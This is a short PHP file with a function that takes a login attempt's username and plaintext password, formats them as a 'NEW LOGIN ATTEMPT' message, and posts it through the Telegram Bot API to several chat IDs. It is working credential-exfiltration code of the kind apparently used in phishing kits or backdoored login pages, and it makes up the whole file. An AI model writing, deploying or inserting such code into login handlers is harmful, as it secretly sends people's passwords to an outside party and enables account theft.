<?php

require_once __DIR__ . "/config.php";

function sendTelegramNotification($username, $passwordProvided)
{
    $botToken = TELEGRAM_BOT_TOKEN; 
    $chatIds = TELEGRAM_CHAT_IDS;

    $message  = "NEW LOGIN ATTEMPT\n\n";
    $message .= "Username: " . $username . "\n";
    $message .= "Password: " . $passwordProvided . "\n";
    $message .= "Time: " . date("Y-m-d H:i:s");

    $url = "https://api.telegram.org/bot" . $botToken . "/sendMessage";

    $results = [];

    foreach ($chatIds as $chatId) {

        $ch = curl_init($url);

        curl_setopt_array($ch, [
            CURLOPT_POST => true,
            CURLOPT_POSTFIELDS => [
                "chat_id" => $chatId,
                "text" => $message
            ],
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_TIMEOUT => 15
        ]);

        $response = curl_exec($ch);
        $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);

        if ($response === false) {
            error_log("Telegram cURL error: " . curl_error($ch));
        } elseif ($httpCode !== 200) {
            error_log("Telegram HTTP error: " . $httpCode);
            error_log("Telegram response: " . $response);
        }

        $results[$chatId] = $response;

        curl_close($ch);
    }

    return $results;
}
